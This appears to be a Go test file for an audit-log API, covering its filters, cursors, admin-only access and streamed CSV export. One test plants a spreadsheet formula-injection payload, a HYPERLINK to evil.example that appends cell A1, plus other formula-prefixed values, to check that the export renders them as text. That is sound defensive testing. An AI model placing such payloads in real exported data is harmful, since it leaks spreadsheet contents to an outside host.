package httpapi

import (
	"bytes"
	"context"
	"encoding/csv"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"iter"
	"log/slog"
	"maps"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/ohmyrasp/control-plane/internal/control"
	"github.com/ohmyrasp/control-plane/internal/control/storetest"
	"github.com/ohmyrasp/control-plane/internal/tenancy"
)

// recordAudit writes one entry of action by actor under each resource.
func recordAudit(t *testing.T, store control.Store, actor storetest.Actor, action string, resources ...string) {
	t.Helper()
	for _, resource := range resources {
		if err := store.RecordAuditLog(actor.In(t.Context()), control.AuditAction(action), resource, map[string]any{"note": "kept " + resource}); err != nil {
			t.Fatal(err)
		}
	}
}

// The contract lists the actions the server records, so a client can put each
// into words: the constants control declares, all of them, in one order.
func TestAuditActionsAreTheContractsEnum(t *testing.T) {
	var recorded, enumerated []string
	for _, action := range control.AuditActions {
		recorded = append(recorded, string(action))
	}
	for _, value := range spec.Components.Schemas["AuditAction"].Value.Enum {
		enumerated = append(enumerated, value.(string))
	}
	if declared := declaredStrings(t, "../control/audit_actions.go", "Audit"); !slices.Equal(declared, recorded) {
		t.Errorf("control/audit_actions.go declares the actions %q, AuditActions lists %q", declared, recorded)
	}
	if !slices.Equal(recorded, enumerated) {
		t.Errorf("AuditActions lists %q, the contract enumerates %q", recorded, enumerated)
	}
}

// The list answers newest first in pages a cursor continues, with each actor
// as it was recorded, and takes each filter the contract declares.
func TestAuditLogsListWithFiltersPagesAndActors(t *testing.T) {
	now := time.Date(2026, 5, 31, 0, 0, 0, 0, time.UTC)
	store := testStore(t, func() time.Time { return now })
	client := newTestClientWithServer(t, NewServer(store, slog.New(slog.NewTextHandler(io.Discard, nil))))
	token := client.login(t)
	ada, _ := client.createUser(t, "ada@example.test", []control.Role{control.RoleViewer}, tenancy.Only("app_default"))
	// Entry pol_N is recorded at minute N.
	adaActor := storetest.SignIn(t, store, "ada@example.test", testUserPassword)
	record := func(minute int, actor storetest.Actor, action string) {
		now = time.Date(2026, 5, 31, 0, minute, 0, 0, time.UTC)
		recordAudit(t, store, actor, action, fmt.Sprintf("pol_%d", minute))
	}
	record(1, adaActor, "policy.assign")
	record(2, adaActor, "policy.assign")
	record(3, adaActor, "policy.assign")
	record(4, client.adminActor(t), "policy.assign")
	record(5, client.adminActor(t), "user.update")

	page := client.request(t, http.MethodGet, "/api/v1/audit-logs?action=policy.assign&limit=3", token, nil)
	items := arrayValue(t, page, "items")
	resources := func(items []any) []string {
		var out []string
		for _, item := range items {
			out = append(out, item.(map[string]any)["resource"].(string))
		}
		return out
	}
	if got := resources(items); !slices.Equal(got, []string{"pol_4", "pol_3", "pol_2"}) {
		t.Fatalf("expected the newest three entries of the action, got %v", got)
	}
	cursor := stringValue(t, page, "next_cursor")
	next := client.request(t, http.MethodGet, "/api/v1/audit-logs?action=policy.assign&limit=3&cursor="+url.QueryEscape(cursor), token, nil)
	if got := resources(arrayValue(t, next, "items")); !slices.Equal(got, []string{"pol_1"}) {
		t.Fatalf("expected the oldest entry on the second page, got %v", got)
	}
	if _, more := next["next_cursor"]; more {
		t.Fatalf("expected the last page to name no cursor, got %v", next["next_cursor"])
	}

	entry := items[1].(map[string]any)
	want := map[string]any{"kind": "user", "id": ada.ID, "name": ada.Name, "email": "ada@example.test"}
	if actor := objectValue(t, entry, "actor"); fmt.Sprint(actor) != fmt.Sprint(want) {
		t.Fatalf("expected the actor as recorded, got %v want %v", actor, want)
	}
	if details := objectValue(t, entry, "details"); details["note"] != "kept pol_3" {
		t.Fatalf("expected the details, got %v", details)
	}

	for query, want := range map[string][]string{
		"actor_id=" + ada.ID + "&action=policy.assign":                           {"pol_3", "pol_2", "pol_1"},
		"actor_id=" + ada.ID + "&resource=pol_2":                                 {"pol_2"},
		"resource=pol_":                                                          {"pol_5", "pol_4", "pol_3", "pol_2", "pol_1"},
		"action=user.update":                                                     {"pol_5"},
		"action=policy":                                                          nil,
		"action=policy.assign&to=2026-05-31T00:01:00Z":                           nil,
		"action=policy.assign&from=2099-01-01T00:00:00Z":                         nil,
		"action=policy.assign&from=2026-05-31T00:03:00Z":                         {"pol_4", "pol_3"},
		"action=policy.assign&to=2026-05-31T00:03:00Z":                           {"pol_2", "pol_1"},
		"action=policy.assign&from=2026-05-31T00:02:00Z&to=2026-05-31T00:04:00Z": {"pol_3", "pol_2"},
	} {
		got := resources(arrayValue(t, client.request(t, http.MethodGet, "/api/v1/audit-logs?"+query, token, nil), "items"))
		if !slices.Equal(got, want) && !(len(got) == 0 && len(want) == 0) {
			t.Errorf("?%s: got %v want %v", query, got, want)
		}
	}
}

func TestAuditLogsRefuseWhatTheContractDoesNotAllow(t *testing.T) {
	client := newTestClient(t)
	token := client.login(t)
	recordAudit(t, client.store, client.adminActor(t), "cursor.test", "one", "two")
	other := client.request(t, http.MethodGet, "/api/v1/audit-logs?limit=1", token, nil)
	cursor := stringValue(t, other, "next_cursor")
	for name, tc := range map[string]struct {
		query string
		field string
		code  string
	}{
		"to before from": {"from=2026-05-31T12:00:00Z&to=2026-05-31T11:00:00Z", "/to", "out_of_range"},
		// Both round up to the same microsecond, which must not hide that
		// the window is reversed.
		"to before from by less than a microsecond": {"from=2026-01-01T00:00:00.000000900Z&to=2026-01-01T00:00:00.000000100Z", "/to", "out_of_range"},
		"a time that is no time":                    {"from=yesterday", "/from", "invalid_format"},
		"a limit of zero":                           {"limit=0", "/limit", "out_of_range"},
		"a limit over the cap":                      {"limit=201", "/limit", "out_of_range"},
		"a long action":                             {"action=" + strings.Repeat("a", 101), "/action", "too_long"},
		"a long resource":                           {"resource=" + strings.Repeat("a", 201), "/resource", "too_long"},
		"a made-up cursor":                          {"cursor=bogus", "/cursor", "invalid_format"},
		"another list's cursor":                     {"action=x&cursor=" + url.QueryEscape(cursor), "/cursor", "not_allowed"},
	} {
		rec := client.raw(t, http.MethodGet, "/api/v1/audit-logs?"+tc.query, token, nil, nil)
		if rec.Code != http.StatusBadRequest || !strings.Contains(rec.Body.String(), `"path":"`+tc.field+`"`) || !strings.Contains(rec.Body.String(), `"code":"`+tc.code+`"`) {
			t.Errorf("%s: expected 400 with %s %s, got %d %s", name, tc.field, tc.code, rec.Code, rec.Body.String())
		}
	}
}

// A cursor continues the list it came from: replayed with any filter changed,
// added or dropped it is refused, including a bound at the Unix epoch, which
// must not be mistaken for no bound.
func TestAuditCursorsContinueOnlyTheListTheyCameFrom(t *testing.T) {
	client := newTestClient(t)
	token := client.login(t)
	recordAudit(t, client.store, client.adminActor(t), "cursor.test", "one", "two", "three")
	base := map[string]string{
		"actor_id": testAdminID,
		"action":   "cursor.test",
		"resource": "t",
		"from":     "2020-01-01T00:00:00Z",
		"to":       "2099-01-01T00:00:00Z",
	}
	query := func(params map[string]string) string {
		values := url.Values{"limit": {"1"}}
		for name, value := range params {
			values.Set(name, value)
		}
		return values.Encode()
	}
	cursorFor := func(params map[string]string) string {
		t.Helper()
		page := client.request(t, http.MethodGet, "/api/v1/audit-logs?"+query(params), token, nil)
		return stringValue(t, page, "next_cursor")
	}
	replay := func(params map[string]string, cursor string) *httptest.ResponseRecorder {
		with := maps.Clone(params)
		with["cursor"] = cursor
		return client.raw(t, http.MethodGet, "/api/v1/audit-logs?"+query(with), token, nil, nil)
	}
	cursor := cursorFor(base)
	if rec := replay(base, cursor); rec.Code != http.StatusOK {
		t.Fatalf("expected the cursor to continue its own list, got %d %s", rec.Code, rec.Body.String())
	}
	for _, change := range []struct{ name, value string }{
		{"actor_id", "usr_other"}, {"action", "cursor.other"}, {"resource", "u"},
		{"from", "2020-01-01T00:00:01Z"}, {"to", "2099-01-01T00:00:01Z"},
	} {
		changed := maps.Clone(base)
		changed[change.name] = change.value
		assertCursorRefused(t, replay(changed, cursor), "changing "+change.name)
		dropped := maps.Clone(base)
		delete(dropped, change.name)
		assertCursorRefused(t, replay(dropped, cursor), "dropping "+change.name)
		// And the other way round: a cursor from the list without the filter.
		without := cursorFor(dropped)
		assertCursorRefused(t, replay(base, without), "adding "+change.name)
	}
	// An epoch or first-instant bound is a bound, not the absence of one.
	unbounded := map[string]string{"action": "cursor.test"}
	cursor = cursorFor(unbounded)
	for name, value := range map[string]string{
		"from": "1970-01-01T00:00:00Z", "to": "1970-01-01T00:00:00Z",
		"from first instant": "0001-01-01T00:00:00Z", "to first instant": "0001-01-01T00:00:00Z",
	} {
		params := maps.Clone(unbounded)
		params[strings.SplitN(name, " ", 2)[0]] = value
		assertCursorRefused(t, replay(params, cursor), "adding the bound "+name)
	}
}

func assertCursorRefused(t *testing.T, rec *httptest.ResponseRecorder, what string) {
	t.Helper()
	if rec.Code != http.StatusBadRequest || !strings.Contains(rec.Body.String(), `"path":"/cursor"`) || !strings.Contains(rec.Body.String(), `"code":"not_allowed"`) {
		t.Errorf("%s: expected the cursor to be refused as another list's, got %d %s", what, rec.Code, rec.Body.String())
	}
}

// A bound that is present is a bound whatever time it names: the Unix epoch
// and the first instant of year 1 exclude what is after them (a `to`) or
// keep everything (a `from`), and neither is read as no bound.
func TestAuditBoundsAtTheEdgesOfTimeAreStillBounds(t *testing.T) {
	client := newTestClient(t)
	token := client.login(t)
	recordAudit(t, client.store, client.adminActor(t), "bounds.test", "one")
	count := func(query string) int {
		t.Helper()
		return len(arrayValue(t, client.request(t, http.MethodGet, "/api/v1/audit-logs?action=bounds.test&"+query, token, nil), "items"))
	}
	for query, want := range map[string]int{
		"":                          1,
		"to=1970-01-01T00:00:00Z":   0,
		"to=0001-01-01T00:00:00Z":   0,
		"from=1970-01-01T00:00:00Z": 1,
		"from=0001-01-01T00:00:00Z": 1,
		"from=0001-01-01T00:00:00Z&to=0001-01-01T00:00:00Z": 0,
	} {
		if got := count(query); got != want {
			t.Errorf("?%s: expected %d entries, got %d", query, want, got)
		}
	}
	// The export applies the same bounds.
	if rows := readCSV(t, client.raw(t, http.MethodGet, "/api/v1/audit-logs/export?action=bounds.test&to=0001-01-01T00:00:00Z", token, nil, nil)); len(rows) != 1 {
		t.Errorf("expected an export up to the first instant to hold only its header, got %d rows", len(rows))
	}
}

// Audit entries are the administrators'; every other role is refused the list,
// an entry and the export, and a signed-out caller is asked to sign in.
func TestAuditLogsAreForAdministratorsOnly(t *testing.T) {
	client := newTestClient(t)
	admin := client.login(t)
	entry := arrayValue(t, client.request(t, http.MethodGet, "/api/v1/audit-logs?limit=1", admin, nil), "items")[0].(map[string]any)["id"].(string)
	_, viewer := client.createUser(t, "viewer@example.test", []control.Role{control.RoleViewer}, tenancy.All())
	_, engineer := client.createUser(t, "engineer@example.test", []control.Role{control.RoleSecurityEngineer}, tenancy.Only("app_default"))
	for _, path := range []string{"/api/v1/audit-logs", "/api/v1/audit-logs/" + entry, "/api/v1/audit-logs/export"} {
		for name, token := range map[string]string{"viewer": viewer, "security engineer": engineer} {
			assertErrorBody(t, client.raw(t, http.MethodGet, path, token, nil, nil), http.StatusForbidden, map[string]any{"error": "forbidden", "message": "You do not have permission to do this."})
			_ = name
		}
		assertErrorBody(t, client.raw(t, http.MethodGet, path, "", nil, nil), http.StatusUnauthorized, map[string]any{"error": "unauthorized", "message": "Authentication is required."})
	}
}

// An entry opens by its id wherever it is in the list, as the list shows it,
// and an id that is no entry is 404. The export's path is not an entry id.
func TestAuditLogEntryOpensById(t *testing.T) {
	client := newTestClient(t)
	token := client.login(t)
	recordAudit(t, client.store, client.adminActor(t), "policy.assign", "pol_old")
	for i := range 3 {
		recordAudit(t, client.store, client.adminActor(t), "user.update", fmt.Sprintf("usr_%d", i))
	}
	all := arrayValue(t, client.request(t, http.MethodGet, "/api/v1/audit-logs?resource=pol_old", token, nil), "items")
	listed := all[0].(map[string]any)
	got := client.request(t, http.MethodGet, "/api/v1/audit-logs/"+listed["id"].(string), token, nil)
	if fmt.Sprint(got) != fmt.Sprint(listed) {
		t.Fatalf("expected the entry as the list shows it\n got: %v\nlist: %v", got, listed)
	}
	assertErrorBody(t, client.raw(t, http.MethodGet, "/api/v1/audit-logs/aud_missing", token, nil, nil), http.StatusNotFound,
		map[string]any{"error": "not_found", "message": "The requested resource does not exist."})
	if rec := client.raw(t, http.MethodGet, "/api/v1/audit-logs/export", token, nil, nil); rec.Code != http.StatusOK || !strings.HasPrefix(rec.Header().Get("Content-Type"), "text/csv") {
		t.Fatalf("expected the export, got %d %s", rec.Code, rec.Header().Get("Content-Type"))
	}
}

// An entry names what the action was done to, as it was called then: also when
// the change did not touch the name, and after the thing is renamed or gone.
func TestAuditEntriesNameWhatTheActionWasDoneTo(t *testing.T) {
	client := newTestClientWithServer(t, NewServer(testStore(t, time.Now), discardLogger()))
	token := client.login(t)
	app, envID := client.createApplication(t, "payments-api")
	agentID := client.registerAgent(t, appHeaders(app.ID, app.Secret), envID, "pay-1")
	policyID := client.createPolicy(t, "Strict", []control.Rule{{Name: "Log exec", Hook: "command", Action: "log", Expression: "message contains exec"}})
	person, _ := client.createUser(t, "ada@example.test", []control.Role{control.RoleViewer}, tenancy.All())
	rule := client.createAlertRule(t, control.AlertRule{Name: "Attacks", EventType: "attack", Severity: "high", Target: "https://hooks.example.test/T0/secret"})

	appPath, scope := "/api/v1/applications/"+app.ID, map[string]any{"kind": "environment", "application_id": app.ID, "environment_id": envID}
	newest := func(action string) map[string]any {
		t.Helper()
		return arrayValue(t, client.get(t, "/api/v1/audit-logs?limit=1&action="+action, token), "items")[0].(map[string]any)
	}
	for _, step := range []struct {
		method, path string
		body         map[string]any
		action, name string
	}{
		{http.MethodPatch, appPath, map[string]any{"expected_revision": 1, "description": "Takes payments"}, "application.update", "payments-api"},
		{http.MethodPatch, appPath + "/environments/" + envID, map[string]any{"expected_revision": 1, "kind": "staging"}, "environment.update", "production"},
		{http.MethodPatch, appPath + "/settings", map[string]any{"expected_revision": client.get(t, appPath+"/settings", token)["revision"], "hardening": map[string]any{"mode": "monitor"}}, "settings.update", "payments-api"},
		{http.MethodPatch, "/api/v1/agents/" + agentID, map[string]any{"expected_revision": 1, "ignored": true}, "agent.update", "pay-1"},
		{http.MethodPatch, "/api/v1/agents/" + agentID, map[string]any{"expected_revision": 2, "alias": "Till 1"}, "agent.update", "Till 1"},
		{http.MethodPatch, "/api/v1/policies/" + policyID, map[string]any{"expected_revision": 1, "description": "Blocks"}, "policy.update", "Strict"},
		{http.MethodPost, "/api/v1/policies/" + policyID + "/versions", map[string]any{"based_on_latest": 1, "rules": []any{map[string]any{"name": "Block exec", "hook": "command", "action": "block", "expression": "message contains exec"}}}, "policy.version.create", "Strict"},
		{http.MethodPost, "/api/v1/policy-assignments", map[string]any{"expected_revision": 0, "scope": scope, "action": "assign", "policy_id": policyID, "version": 2}, "policy.assignment.change", "Strict"},
		{http.MethodPost, "/api/v1/policy-assignments", map[string]any{"expected_revision": 1, "scope": scope, "action": "unassign"}, "policy.assignment.change", "Strict"},
		{http.MethodPatch, "/api/v1/alert-rules/" + rule, map[string]any{"expected_revision": 1, "enabled": false}, "alert_rule.update", "Attacks"},
		{http.MethodPatch, "/api/v1/users/" + person.ID, map[string]any{"expected_revision": 1, "name": "Ada"}, "user.update", "ada@example.test"},
		{http.MethodDelete, "/api/v1/users/" + person.ID, nil, "user.delete", "ada@example.test"},
		{http.MethodPatch, appPath, map[string]any{"expected_revision": 2, "name": "checkout-api"}, "application.update", "checkout-api"},
		{http.MethodDelete, appPath, nil, "application.delete", "checkout-api"},
	} {
		client.request(t, step.method, step.path, token, step.body)
		if entry := newest(step.action); entry["resource_name"] != step.name {
			t.Errorf("%s %s %v: expected the %s entry to name %q, got %v", step.method, step.path, step.body, step.action, step.name, entry)
		}
	}
	if created := newest("application.create"); created["resource_name"] != "payments-api" {
		t.Errorf("expected the entry to keep the name the application was created with, got %v", created)
	}
	if details := objectValue(t, newest("policy.assignment.change"), "details"); details["application_name"] != "payments-api" || details["environment_name"] != "production" {
		t.Errorf("expected an assignment to name its scope, got %v", details)
	}
	// Signing in is done to nothing that has a name.
	if name, named := newest("auth.login")["resource_name"]; named {
		t.Errorf("expected a sign-in to name nothing, got %v", name)
	}
	rows := readCSV(t, client.raw(t, http.MethodGet, "/api/v1/audit-logs/export?action=application.delete", token, nil, nil))
	if last := len(rows[0]) - 1; len(rows) != 2 || rows[0][last] != "resource_name" || rows[1][last] != "checkout-api" {
		t.Errorf("expected the export to name the application in its last column, got %q", rows)
	}
}

func readCSV(t *testing.T, rec *httptest.ResponseRecorder) [][]string {
	t.Helper()
	if rec.Code != http.StatusOK {
		t.Fatalf("export: %d %s", rec.Code, rec.Body.String())
	}
	rows, err := csv.NewReader(bytes.NewReader(rec.Body.Bytes())).ReadAll()
	if err != nil {
		t.Fatalf("the export is not CSV: %v", err)
	}
	return rows
}

// A spreadsheet runs a cell that starts with =, +, - or @ as a formula, and
// the log holds text anyone can influence: names, resources, details.
func TestAuditExportKeepsSpreadsheetsFromRunningFormulas(t *testing.T) {
	client := newTestClient(t)
	token := client.login(t)
	attacker, err := client.store.CreateUser(client.adminActor(t).In(t.Context()), control.NewUser{
		Email: "attacker@example.test", Name: `=HYPERLINK("http://evil.example/?"&A1,"x")`, Password: testUserPassword,
		Roles: []control.Role{control.RoleViewer}, Access: control.UserAccess{Mode: control.AccessAll},
	})

	if err != nil {
		t.Fatal(err)
	}
	recordAudit(t, client.store, storetest.SignIn(t, client.store, attacker.Email, testUserPassword), "formula.test",
		"=1+1", "+1", "-1", "@SUM(A1)", "\t=1", "\r=1", " =1+1", "  @SUM(A1)", "\n=1+1", "plain", "a=b")
	// An address can start with a marker too.
	mailer, err := client.store.CreateUser(client.adminActor(t).In(t.Context()), control.NewUser{
		Email: "+1-evil@example.test", Name: "Mailer", Password: testUserPassword,
		Roles: []control.Role{control.RoleViewer}, Access: control.UserAccess{Mode: control.AccessAll},
	})

	if err != nil {
		t.Fatal(err)
	}
	recordAudit(t, client.store, storetest.SignIn(t, client.store, mailer.Email, testUserPassword), "formula.test", "by-mailer")
	if rows := readCSV(t, client.raw(t, http.MethodGet, "/api/v1/audit-logs/export?action=formula.test&actor_id="+mailer.ID, token, nil, nil)); len(rows) != 2 || rows[1][5] != "'+1-evil@example.test" {
		t.Fatalf("expected the actor's email to be text, got %q", rows)
	}
	rec := client.raw(t, http.MethodGet, "/api/v1/audit-logs/export?action=formula.test&actor_id="+attacker.ID, token, nil, nil)
	rows := readCSV(t, rec)
	if got, want := rows[0], []string{"id", "created_at", "actor_kind", "actor_id", "actor_name", "actor_email", "action", "resource", "details", "resource_name"}; !slices.Equal(got, want) {
		t.Fatalf("expected the header %v, got %v", want, got)
	}
	var resources []string
	for _, row := range rows[1:] {
		resources = append(resources, row[7])
		// The details are a JSON object, so a cell starting with { is no
		// formula, and they read back as recorded.
		var details map[string]any
		if err := json.Unmarshal([]byte(row[8]), &details); err != nil || details["note"] != "kept "+strings.TrimPrefix(row[7], "'") {
			t.Fatalf("expected the details as a JSON object that names the resource, got %q (%v)", row[8], err)
		}
		if row[4] != `'`+`=HYPERLINK("http://evil.example/?"&A1,"x")` {
			t.Fatalf("expected the actor's name to be text, got %q", row[4])
		}
		if row[2] != "user" || row[3] != attacker.ID || row[5] != "attacker@example.test" || row[6] != "formula.test" {
			t.Fatalf("unexpected row %q", row)
		}
	}
	slices.Sort(resources)
	want := []string{"'+1", "'-1", "'=1+1", "'@SUM(A1)", "'\t=1", "'\r=1", "' =1+1", "'  @SUM(A1)", "'\n=1+1", "a=b", "plain"}
	slices.Sort(want)
	if !slices.Equal(resources, want) {
		t.Fatalf("expected every formula-looking resource made text, got %q want %q", resources, want)
	}
	if got := rec.Header().Get("X-Truncated"); got != "false" {
		t.Fatalf("expected X-Truncated false, got %q", got)
	}
	if got := rec.Header().Get("Content-Disposition"); !strings.HasPrefix(got, "attachment;") {
		t.Fatalf("expected a download, got %q", got)
	}
}

// Whitespace and control characters before a formula marker do not hide it
// from a spreadsheet that strips them, and a value that only looks like one
// further in is left alone.
func TestCSVTextMakesWhatLooksLikeAFormulaText(t *testing.T) {
	for value, want := range map[string]string{
		"=1+1":              "'=1+1",
		"+1":                "'+1",
		"-1":                "'-1",
		"@SUM(A1)":          "'@SUM(A1)",
		" =1+1":             "' =1+1",
		"  @SUM(A1)":        "'  @SUM(A1)",
		"\n=1+1":            "'\n=1+1",
		"\n\n  -2":          "'\n\n  -2",
		"\x01=1":            "'\x01=1",
		"\u00a0+1":          "'\u00a0+1",
		"\u3000@A1":         "'\u3000@A1",
		"\t=1":              "'\t=1",
		"\r=1":              "'\r=1",
		"\tplain":           "'\tplain",
		"\rplain":           "'\rplain",
		"":                  "",
		"plain":             "plain",
		"a=b":               "a=b",
		" plain =1":         " plain =1",
		"\nplain":           "\nplain",
		"{\"note\":\"=1\"}": "{\"note\":\"=1\"}",
	} {
		if got := csvText(value); got != want {
			t.Errorf("csvText(%q) = %q, want %q", value, got, want)
		}
	}
}

// The export holds the newest 10,000 matching entries and says when it left
// older ones out, before the first byte of the file.
func TestAuditExportStopsAtTenThousandAndSaysSo(t *testing.T) {
	// The contract's cap, written out so that changing the constant the
	// handler uses cannot change what the test expects.
	const contractCap = 10_000
	tick := time.Date(2026, 5, 31, 0, 0, 0, 0, time.UTC)
	store := testStore(t, func() time.Time { tick = tick.Add(time.Microsecond); return tick })
	client := newTestClientWithServer(t, NewServer(store, slog.New(slog.NewTextHandler(io.Discard, nil))))
	token := client.login(t)
	for i := range contractCap {
		recordAudit(t, client.store, client.adminActor(t), "bulk.test", fmt.Sprintf("bulk-%05d", i))
	}
	exact := client.raw(t, http.MethodGet, "/api/v1/audit-logs/export?action=bulk.test", token, nil, nil)
	if rows := readCSV(t, exact); len(rows) != contractCap+1 || exact.Header().Get("X-Truncated") != "false" {
		t.Fatalf("expected exactly the cap, whole, got %d rows truncated %q", len(rows)-1, exact.Header().Get("X-Truncated"))
	}
	recordAudit(t, client.store, client.adminActor(t), "bulk.test", "bulk-extra")
	over := client.raw(t, http.MethodGet, "/api/v1/audit-logs/export?action=bulk.test", token, nil, nil)
	rows := readCSV(t, over)
	if len(rows) != contractCap+1 || over.Header().Get("X-Truncated") != "true" {
		t.Fatalf("expected the cap and the truncation flag, got %d rows truncated %q", len(rows)-1, over.Header().Get("X-Truncated"))
	}
	if rows[1][7] != "bulk-extra" || rows[len(rows)-1][7] != "bulk-00001" {
		t.Fatalf("expected the newest entries, got %q first and %q last", rows[1][7], rows[len(rows)-1][7])
	}
	narrow := client.raw(t, http.MethodGet, "/api/v1/audit-logs/export?action=bulk.test&resource=bulk-extra", token, nil, nil)
	if rows := readCSV(t, narrow); len(rows) != 2 || narrow.Header().Get("X-Truncated") != "false" {
		t.Fatalf("expected a narrower export to be whole, got %d rows truncated %q", len(rows)-1, narrow.Header().Get("X-Truncated"))
	}
}

// scriptedExport serves entries from a function, so a test decides when each
// one is produced.
type scriptedExport struct {
	entries func(yield func(control.AuditLog, error) bool)
	// closed is closed when the handler releases the export.
	closed chan struct{}
}

func newScriptedExport(entries func(yield func(control.AuditLog, error) bool)) scriptedExport {
	return scriptedExport{entries: entries, closed: make(chan struct{})}
}

func (e scriptedExport) Truncated() bool { return false }
func (e scriptedExport) Entries() iter.Seq2[control.AuditLog, error] {
	return e.entries
}
func (e scriptedExport) Close() error { close(e.closed); return nil }

func (e scriptedExport) assertReleased(t *testing.T, when string) {
	t.Helper()
	select {
	case <-e.closed:
	case <-time.After(10 * time.Second):
		t.Fatalf("the export was not released %s", when)
	}
}

type exportingStore struct {
	control.Store
	export control.AuditExport
}

func (s exportingStore) ExportAuditLogs(context.Context, control.AuditFilter, int) (control.AuditExport, error) {
	return s.export, nil
}

func scriptedEntry(i int) control.AuditLog {
	return control.AuditLog{ID: fmt.Sprintf("aud_%05d", i), Action: "stream.test", Resource: fmt.Sprintf("res-%05d", i), CreatedAt: time.Now(),
		Actor: control.RecordedActor{Kind: control.ActorSystem}, Details: map[string]any{"padding": strings.Repeat("x", 100)}}
}

func serveScripted(t *testing.T, export control.AuditExport) (*httptest.Server, string) {
	t.Helper()
	store := exportingStore{Store: testStore(t, time.Now), export: export}
	server := httptest.NewServer(NewServer(store, slog.New(slog.NewTextHandler(io.Discard, nil))).Routes())
	t.Cleanup(server.Close)
	body, _ := io.ReadAll(must(http.Post(server.URL+"/api/v1/auth/login", "application/json", strings.NewReader(`{"email":"admin@ohmyrasp.local","password":"change-me"}`))).Body)
	_, after, _ := strings.Cut(string(body), `"token":"`)
	token, _, _ := strings.Cut(after, `"`)
	return server, token
}

// Rows reach the client while the store is still producing them, so the
// server holds no more than a few buffers of the file however long the export.
// It reads the socket directly: the test is about what the server has sent.
func TestAuditExportStreamsRowsBeforeTheStoreIsDone(t *testing.T) {
	release := make(chan struct{})
	var once sync.Once
	unblock := func() { once.Do(func() { close(release) }) }
	server, token := serveScripted(t, newScriptedExport(func(yield func(control.AuditLog, error) bool) {
		for i := range 300 {
			if !yield(scriptedEntry(i), nil) {
				return
			}
		}
		<-release
		for i := 300; i < 310; i++ {
			if !yield(scriptedEntry(i), nil) {
				return
			}
		}
	}))
	t.Cleanup(unblock) // runs before the server closes, which waits for the handler
	conn, err := net.Dial("tcp", server.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	fmt.Fprintf(conn, "GET /api/v1/audit-logs/export HTTP/1.1\r\nHost: test\r\nAuthorization: Bearer %s\r\n\r\n", token)
	var received []byte
	buffer := make([]byte, 64*1024)
	for deadline := time.Now().Add(10 * time.Second); len(received) < 20*1024; {
		conn.SetReadDeadline(deadline)
		n, err := conn.Read(buffer)
		received = append(received, buffer[:n]...)
		if err != nil {
			t.Fatalf("expected 20 KiB of rows before the store finished, got %d bytes (%v)", len(received), err)
		}
	}
	if !bytes.Contains(received, []byte("X-Truncated: false")) || !bytes.Contains(received, []byte("res-00000")) || bytes.Contains(received, []byte("res-00309")) {
		t.Fatalf("expected the header and the first rows only, got %d bytes", len(received))
	}
	unblock()
	for deadline := time.Now().Add(10 * time.Second); !bytes.Contains(received, []byte("0\r\n\r\n")); {
		conn.SetReadDeadline(deadline)
		n, err := conn.Read(buffer)
		received = append(received, buffer[:n]...)
		if err != nil {
			t.Fatalf("expected the rest of the file after the release (%v)", err)
		}
	}
	if !bytes.Contains(received, []byte("res-00309")) {
		t.Fatal("expected the last row after the release")
	}
}

// When the snapshot fails after the status line is sent, the response ends
// without the chunked terminator, so the client can tell the file is incomplete.
func TestAuditExportThatFailsMidwayEndsTheResponseBroken(t *testing.T) {
	server, token := serveScripted(t, newScriptedExport(func(yield func(control.AuditLog, error) bool) {
		for i := range 400 {
			if !yield(scriptedEntry(i), nil) {
				return
			}
		}
		yield(control.AuditLog{}, fmt.Errorf("the snapshot is gone"))
	}))
	conn, err := net.Dial("tcp", server.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	fmt.Fprintf(conn, "GET /api/v1/audit-logs/export HTTP/1.1\r\nHost: test\r\nAuthorization: Bearer %s\r\n\r\n", token)
	conn.SetReadDeadline(time.Now().Add(10 * time.Second))
	received, err := io.ReadAll(conn)
	if err != nil && !errors.Is(err, io.EOF) {
		t.Fatalf("expected the server to close the connection, got %v", err)
	}
	if !bytes.Contains(received, []byte("res-00100")) || bytes.HasSuffix(received, []byte("0\r\n\r\n")) {
		t.Fatalf("expected the rows sent so far and no terminating chunk, got %d bytes ending %q", len(received), received[max(0, len(received)-20):])
	}
}

// exportOver requests the export from server with an ordinary Go client that
// gives up after a while, so a response that never starts fails the test
// instead of hanging it.
func exportOver(t *testing.T, server *httptest.Server, token string) (*http.Response, error) {
	t.Helper()
	client := *server.Client()
	client.Timeout = 10 * time.Second
	request, err := http.NewRequestWithContext(t.Context(), http.MethodGet, server.URL+"/api/v1/audit-logs/export", nil)
	if err != nil {
		t.Fatal(err)
	}
	request.Header.Set("Authorization", "Bearer "+token)
	return client.Do(request)
}

// A store that opens its snapshot and fails on the first row can still be
// answered like any other failure: the error envelope, with none of the
// download's headers, because nothing of the file was committed.
func TestAuditExportThatFailsOnItsFirstRowAnswersTheErrorEnvelope(t *testing.T) {
	export := newScriptedExport(func(yield func(control.AuditLog, error) bool) {
		yield(control.AuditLog{}, errors.New("the first row cannot be scanned"))
	})
	server, token := serveScripted(t, export)
	response, err := exportOver(t, server, token)
	if err != nil {
		t.Fatal(err)
	}
	defer response.Body.Close()
	body, _ := io.ReadAll(response.Body)
	if response.StatusCode != http.StatusInternalServerError || !strings.Contains(string(body), `"error":"internal_error"`) {
		t.Fatalf("expected 500 internal_error, got %d %s", response.StatusCode, body)
	}
	for _, name := range []string{"Content-Disposition", "X-Truncated"} {
		if got := response.Header.Get(name); got != "" {
			t.Errorf("expected no %s on an error, got %q", name, got)
		}
	}
	if got := response.Header.Get("Content-Type"); !strings.HasPrefix(got, "application/json") {
		t.Errorf("expected a JSON error, got %q", got)
	}
	export.assertReleased(t, "after the first row failed")
}

// An export with no entries is the header row and nothing else.
func TestAuditExportOfNothingIsTheHeaderRow(t *testing.T) {
	export := newScriptedExport(func(func(control.AuditLog, error) bool) {})
	server, token := serveScripted(t, export)
	response, err := exportOver(t, server, token)
	if err != nil {
		t.Fatal(err)
	}
	defer response.Body.Close()
	rows, err := csv.NewReader(response.Body).ReadAll()
	if err != nil || len(rows) != 1 || !slices.Equal(rows[0], auditCSVHeader) || response.Header.Get("X-Truncated") != "false" {
		t.Fatalf("expected only the header row and X-Truncated false, got %q (%v) %q", rows, err, response.Header.Get("X-Truncated"))
	}
	export.assertReleased(t, "after an empty export")
}

// The first row is flushed as soon as it is written, so a client of a short
// export that then waits on the store sees the file begin: an ordinary Go
// client reads the header row and the first row while the producer is still
// blocked, and the rest after it is released.
